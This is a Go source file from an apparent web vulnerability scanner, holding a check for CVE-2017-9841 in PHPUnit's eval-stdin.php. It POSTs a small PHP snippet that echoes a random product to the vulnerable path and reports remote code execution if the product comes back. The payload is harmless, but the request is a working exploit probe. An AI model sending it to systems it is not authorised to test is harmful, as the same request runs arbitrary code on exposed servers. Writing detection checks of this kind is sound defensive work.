package apps

import (
	"context"
	"math/rand/v2"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(PHPUnitEval{}) }

const rulePHPUnitEval = "app.phpunit.cve-2017-9841"

// phpunitEval is where PHPUnit's eval-stdin.php sits in a Composer project.
const phpunitEval = "vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"

// maxPHPUnitDirs bounds the directories tried beside the root.
const maxPHPUnitDirs = 5

// PHPUnitEval checks for CVE-2017-9841: PHPUnit before 4.8.28 and 5.6.3
// ships src/Util/PHP/eval-stdin.php, which runs the PHP in a request's
// body; where a Composer project's vendor directory is served, anyone can
// run code. It POSTs code that echoes the product of two random numbers to
// the file, at the root and under the first directory of crawled pages
// (where applications are often installed), and reports the product in the
// response, which only PHP running the code prints.
type PHPUnitEval struct{}

func (PHPUnitEval) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.phpunit",
		Name: "PHPUnit eval-stdin.php (CVE-2017-9841)",
		Description: "POSTs PHP that echoes a product to vendor/phpunit/.../eval-stdin.php at the root and under crawled " +
			"directories, and reports the product in the response.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "php")},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "php", "rce"},
		Rules:         []string{rulePHPUnitEval},
	}
}

// phpunitDirs are the root and the first directories of crawled pages.
func phpunitDirs(env *engine.Env) []string {
	dirs := []string{"/"}
	seen := map[string]bool{"/": true}
	for _, ex := range pages(env) {
		if len(dirs) > maxPHPUnitDirs {
			break
		}
		first, rest, ok := strings.Cut(strings.TrimPrefix(ex.Request.URL.Path, "/"), "/")
		if !ok || first == "" || rest == "" && !strings.HasSuffix(ex.Request.URL.Path, "/") {
			continue
		}
		if d := "/" + first + "/"; !seen[d] {
			seen[d] = true
			dirs = append(dirs, d)
		}
	}
	return dirs
}

func (PHPUnitEval) Run(ctx context.Context, env *engine.Env) error {
	origin := &url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host}
	for _, d := range phpunitDirs(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		a, b := 1000+rand.IntN(9000), 1000+rand.IntN(9000) //nolint:gosec // a marker, not a secret
		want := "yw" + strconv.Itoa(a*b)
		code := "<?php echo 'yw'.(" + strconv.Itoa(a) + "*" + strconv.Itoa(b) + ");"
		u := origin.ResolveReference(&url.URL{Path: d + phpunitEval}).String()
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, strings.NewReader(code))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "text/plain")
		ex, err := env.HTTP.Do(req)
		if err != nil || !strings.Contains(string(ex.Body), want) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = code
		ev.Highlight = want
		ev.Data = map[string]string{"how": "the response holds the product the posted PHP computed: the file runs the code it's sent"}
		env.Emit(finding.Finding{RuleID: rulePHPUnitEval, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u, Method: http.MethodPost}, Evidence: ev})
		return nil
	}
	return nil
}
